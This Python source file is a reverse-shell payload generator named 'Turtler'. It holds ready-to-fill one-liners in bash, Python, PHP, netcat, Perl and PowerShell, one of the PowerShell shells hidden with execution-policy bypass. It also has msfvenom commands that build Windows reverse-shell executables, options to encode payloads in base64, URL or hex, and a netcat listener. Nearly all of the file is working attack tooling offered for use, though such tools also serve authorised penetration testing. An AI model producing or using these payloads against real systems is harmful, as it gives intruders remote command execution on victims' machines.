import argparse
import os
import sys
from colorama import Fore, Style
import socket

if os.name.startswith('posix'):
    import fcntl

import struct
import base64
import subprocess
import random
import urllib.parse


LINUX_TEMPLATES = {
    "bash":[
        "bash -i >& /dev/tcp/[ATTACKER_IP]/[ATTACKER_PORT] 0>&1",
        "0<&196;exec 196<>/dev/tcp/[ATTACKER_IP]/[ATTACKER_PORT]; bash <&196 >&196 2>&196"
    ],
    "python":[
        "export RHOST=\"[ATTACKER_IP]\";export RPORT=[ATTACKER_PORT];python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv(\"RHOST\"),int(os.getenv(\"RPORT\"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"[SHELL]\")'",
        "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"[ATTACKER_IP]\",[ATTACKER_PORT]));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"[SHELL]\")'"
    ],
    "php":[
        "php -r '$sock=fsockopen(\"[ATTACKER_IP]\",[ATTACKER_PORT]);exec(\"[SHELL] -i <&3 >&3 2>&3\");'",
        "php -r '$sock=fsockopen(\"[ATTACKER_IP]\",[ATTACKER_PORT]);system(\"[SHELL] -i <&3 >&3 2>&3\");'",
    ],
    "nc":[
        "nc -e [SHELL] [ATTACKER_IP] [ATTACKER_PORT]",
        "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|[SHELL] -i 2>&1|nc [ATTACKER_IP] [ATTACKER_PORT] >/tmp/f"
    ],
    "perl":[
        "perl -e 'use Socket;$i=\"[ATTACKER_IP]\";$p=[ATTACKER_PORT];socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"        
        "perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,\"[ATTACKER_IP]:[ATTACKER_PORT]\");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'"
    ]
}

WINDOWS_TEMPLATES = {
    
    "powershell":[
        '$LHOST = "[ATTACKER_IP]"; $LPORT = [ATTACKER_PORT]; $TCPClient = New-Object Net.Sockets.TCPClient($LHOST, $LPORT); $NetworkStream = $TCPClient.GetStream(); $StreamReader = New-Object IO.StreamReader($NetworkStream); $StreamWriter = New-Object IO.StreamWriter($NetworkStream); $StreamWriter.AutoFlush = $true; $Buffer = New-Object System.Byte[] 1024; while ($TCPClient.Connected) { while ($NetworkStream.DataAvailable) { $RawData = $NetworkStream.Read($Buffer, 0, $Buffer.Length); $Code = ([text.encoding]::UTF8).GetString($Buffer, 0, $RawData -1) }; if ($TCPClient.Connected -and $Code.Length -gt 1) { $Output = try { Invoke-Expression ($Code) 2>&1 } catch { $_ }; $StreamWriter.Write("$Output`n"); $Code = $null } }; $TCPClient.Close(); $NetworkStream.Close(); $StreamReader.Close(); $StreamWriter.Close()',
        "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('[ATTACKER_IP]',[ATTACKER_PORT]);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"",
        "powershell -nop -W hidden -noni -ep bypass -c \"$TCPClient = New-Object Net.Sockets.TCPClient('[ATTACKER_IP]', [ATTACKER_PORT]);$NetworkStream = $TCPClient.GetStream();$StreamWriter = New-Object IO.StreamWriter($NetworkStream);function WriteToStream ($String) {[byte[]]$script:Buffer = 0..$TCPClient.ReceiveBufferSize | % {0};$StreamWriter.Write($String + 'SHELL> ');$StreamWriter.Flush()}WriteToStream '';while(($BytesRead = $NetworkStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {$Command = ([text.encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1);$Output = try {Invoke-Expression $Command 2>&1 | Out-String} catch {$_ | Out-String}WriteToStream ($Output)}$StreamWriter.Close()\""
        ],
    "msfvenom-exe":[
        "msfvenom -p windows/shell_reverse_tcp LHOST=[ATTACKER_IP] LPORT=[ATTACKER_PORT] -f exe -o [OUTPUT_FILE] -a x86",
        "msfvenom -p windows/x64/shell_reverse_tcp LHOST=[ATTACKER_IP] LPORT=[ATTACKER_PORT] -f exe -o [OUTPUT_FILE]"
    ],
    "nc.exe":[
        "nc.exe -e [SHELL] [ATTACKER_IP] [ATTACKER_PORT]"
    ]
}


def argument_parser():
    banner = f"""{Fore.GREEN}
  _____     ____    _______
 /      \\  |  o | < TURTLE)
|        |/ ___\\|   \\____/
|_________/
|_|_| |_|_|
{Style.RESET_ALL}
"""
    print(banner)
    parser = argparse.ArgumentParser(description=f"Turtler: Creates reverse shells... Get it?.")
    parser.add_argument('-i', '--ip-address', type=str, help='Your local IP or interface.',required=False)
    parser.add_argument('-p', '--port', type=int, help='The port to host the reverse shell on. If omitted will select a random one.', required=False)
    parser.add_argument('-v', '--verbose', action='store_true', help='Enable verbose output.', required=False)
    parser.add_argument('-t', '--type', type=str, choices=list(LINUX_TEMPLATES.keys()) + list(WINDOWS_TEMPLATES.keys()), help='The type of reverse shell to create.', required=False, default=None)
    parser.add_argument('-e', '--encode', type=str, choices=['base64','base64url','url', 'hex'], help='The encoding to use for the reverse shell.', required=False, default=None)
    parser.add_argument('-s', '--shell', type=str, choices=['bash', 'sh'], help='The shell to use (defaults to bash).', required=False, default='bash')
    parser.add_argument('-c','--choice', type=int, help='Which payload to use (defaults to the first)', required=False, default=0)
    parser.add_argument('-o','--output', type=str, help='File to save the generated payload to.', required=False, default=None)
    parser.add_argument('-P','--platform', type=str, choices=['linux', 'windows'], help='The platform for the reverse shell (defaults to Linux).', required=False, default='linux')

    parser.add_argument('-l','--list', action='store_true', help='List all available payloads.', required=False, default=False)
    parser.add_argument('--interactive', action='store_true', help='Start listening on netcat in the script (default: False).', required=False, default=False)
    
    return parser


class Turtler:

    def __init__(
                self,
                 ip_address_or_interface=None,
                 port=None,
                 reverse_shell_type=None,
                 shell = None,
                 encoding=None,
                 verbose=False,
                 interactive=False,
                 choice=0,
                 wants_to_list=False,
                 output_file=None,
                 platform='linux'
                 ):
        self.ip_address_or_interface = ip_address_or_interface
        self.port = port
        self.shell_type = reverse_shell_type
        self.shell = shell
        self.encoding = encoding
        self.verbose = verbose
        self.interactive = interactive
        self.choice = choice
        self.list = wants_to_list
        self.platform = platform
        self.output_file = output_file

        if not self.ip_address_or_interface:
            print(f"{Fore.RED}[-] Error: You must specify an IP address or interface with -i or --ip-address.{Style.RESET_ALL}")
            sys.exit(1)
        
        if self.platform == 'windows':
            self.platform_templates = WINDOWS_TEMPLATES
        else:
            self.platform_templates = LINUX_TEMPLATES

        if wants_to_list:
            self.list_payloads()

        if not self.port:
            print(f"{Fore.YELLOW}[!] No port specified, selecting a random port...{Style.RESET_ALL}")
            self.port = self.get_random_port()




        # Check if the IP is an IP address or an interface name
        if self.ip_address_or_interface and not self.is_valid_ip(self.ip_address_or_interface):
            # If it's not a valid IP, treat it as an interface name
            self.ip_address_or_interface = self.get_ip_address_from_interface(self.ip_address_or_interface)
            if not self.ip_address_or_interface:
                print(f"{Fore.RED}[-] Error: Could not determine IP address from interface '{self.ip_address_or_interface}'.{Style.RESET_ALL}")
                sys.exit(1)



    
    
    def is_valid_ip(self, ip):
        try:
            socket.inet_aton(ip)
            return True
        except socket.error:
            return False

    def construct_payload(self):
        if self.shell_type not in self.platform_templates:

            if self.shell_type in WINDOWS_TEMPLATES and self.platform == 'linux':
                print(f"{Fore.RED}[-] Error: The shell type '{self.shell_type}' is only supported on Windows. Please use -P windows to generate a Windows payload.{Style.RESET_ALL}")
                sys.exit(1)

            elif self.shell_type in LINUX_TEMPLATES and self.platform == 'windows':
                print(f"{Fore.RED}[-] Error: The shell type '{self.shell_type}' is only supported on Linux. Please use -P linux to generate a Linux payload.{Style.RESET_ALL}")
                sys.exit(1)

            print(f"{Fore.RED}[-] Error: Unsupported shell type '{self.shell_type}'. Supported types are: {', '.join(self.platform_templates.keys())}{Style.RESET_ALL}")
            sys.exit(1)

        tempaltes = self.platform_templates[self.shell_type]
        if self.choice < 0 or self.choice >= len(tempaltes):
            print(f"{Fore.RED}[-] Error: Invalid choice '{self.choice}'. Must be between 0 and {len(tempaltes) - 1}.{Style.RESET_ALL}")
            sys.exit(1)

        template = tempaltes[self.choice]

        payload = template.replace("[ATTACKER_IP]", self.ip_address_or_interface).replace("[ATTACKER_PORT]", str(self.port)).replace("[SHELL]", self.shell)

        if self.shell_type == "msfvenom-exe":
            if not self.output_file:
                print(f"{Fore.RED}[-] Error: You must specify an output file with -o or --output when using msfvenom-exe.{Style.RESET_ALL}")
                sys.exit(1)
            payload = payload.replace("[OUTPUT_FILE]", self.output_file)
            # Security
            print(f"{Fore.YELLOW}[!] Warning: Executing msfvenom command.{Style.RESET_ALL}")
            subprocess.run(payload, shell=True)
            print(f"{Fore.GREEN}[+] Generated Payload and saved to {self.output_file}{Style.RESET_ALL}")
            return
        
        if self.encoding:
            header = f"{Fore.YELLOW}Before Encoding:\n{Style.RESET_ALL}{payload}\n{Fore.GREEN}After Encoding:\n{Style.RESET_ALL}"

            encoded_payload = self.encode_payload(payload, self.encoding)
            display = f"{header}{encoded_payload}{Style.RESET_ALL}"
            print(display)
        else:
            print(f"{Fore.GREEN}[+] Generated Payload:{Style.RESET_ALL}")
            print(payload + "\n")

        if self.output_file:
            with open(self.output_file, 'a') as f:
                f.write(payload + "\n")

            print(f"{Fore.GREEN}[+] Payload saved to {self.output_file}{Style.RESET_ALL}")



    def list_payloads(self):
        if self.shell_type and self.shell_type not in self.platform_templates:
            print(f"{Fore.RED}[-] Error: Unsupported shell type '{self.shell_type}'. Supported types are: {', '.join(self.platform_templates.keys())}{Style.RESET_ALL}")
            sys.exit(1)

        if self.shell_type:
            print(f"{Fore.GREEN}[+] Available Payloads for {self.shell_type}:{Style.RESET_ALL}")
            for index, template in enumerate(self.platform_templates[self.shell_type]):
                print(f"  [{index}] {template}")
                
        else:
            reverse_shell_types = ', '.join(self.platform_templates)
            print(f"{Fore.YELLOW}Supported Reverse Shell Types for {self.platform.capitalize()}: {reverse_shell_types}{Style.RESET_ALL}")

        
        sys.exit(0)

    def catch_netcat(self):
        input(f"{Fore.GREEN}[+] Press enter to start listening on {self.ip_address_or_interface}:{self.port}...{Style.RESET_ALL}")
        # This doesn't work, spawns a netcat process but doesn't allow for interaction. Need to figure out how to do that.
        try:
            subprocess.run(['nc', '-lvnp', str(self.port)], check=True)
        except KeyboardInterrupt:
            quit_shell = print(f"{Fore.YELLOW}\n[!] Stopped listening on {self.ip_address_or_interface}:{self.port}. {Style.RESET_ALL}")
            print(quit_shell)

    @staticmethod
    def encode_payload(payload, encoding):
        if encoding == 'base64':
            return base64.b64encode(payload.encode('utf-8')).decode('utf-8')
        elif encoding == 'base64url':
            return urllib.parse.quote_plus(base64.b64encode(payload.encode('utf-8')).decode('utf-8'))
        elif encoding == 'url':
            return urllib.parse.quote_plus(payload)
        elif encoding == 'hex':
            return payload.encode('utf-8').hex()
        else:
            raise ValueError(f"Unsupported encoding: {encoding}")

    @staticmethod
    def get_ip_address_from_interface(ifname):
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            try:
                return socket.inet_ntoa(fcntl.ioctl(
                    s.fileno(),
                    0x8915,  # SIOCGIFADDR
                    struct.pack('256s', bytes(ifname[:15], 'utf-8'))
                )[20:24])
            except OSError:
                return None
    @staticmethod
    def get_random_port():
        return random.randint(1024, 65535)

if __name__ == "__main__":
    argument_parser = argument_parser()
    args = argument_parser.parse_args();
    turtler = Turtler(ip_address_or_interface=args.ip_address, port=args.port, reverse_shell_type=args.type,shell=args.shell, encoding=args.encode, verbose=args.verbose,interactive=args.interactive, choice=args.choice, wants_to_list=args.list, output_file=args.output, platform=args.platform);
    turtler.construct_payload();
    if turtler.interactive:
        turtler.catch_netcat();





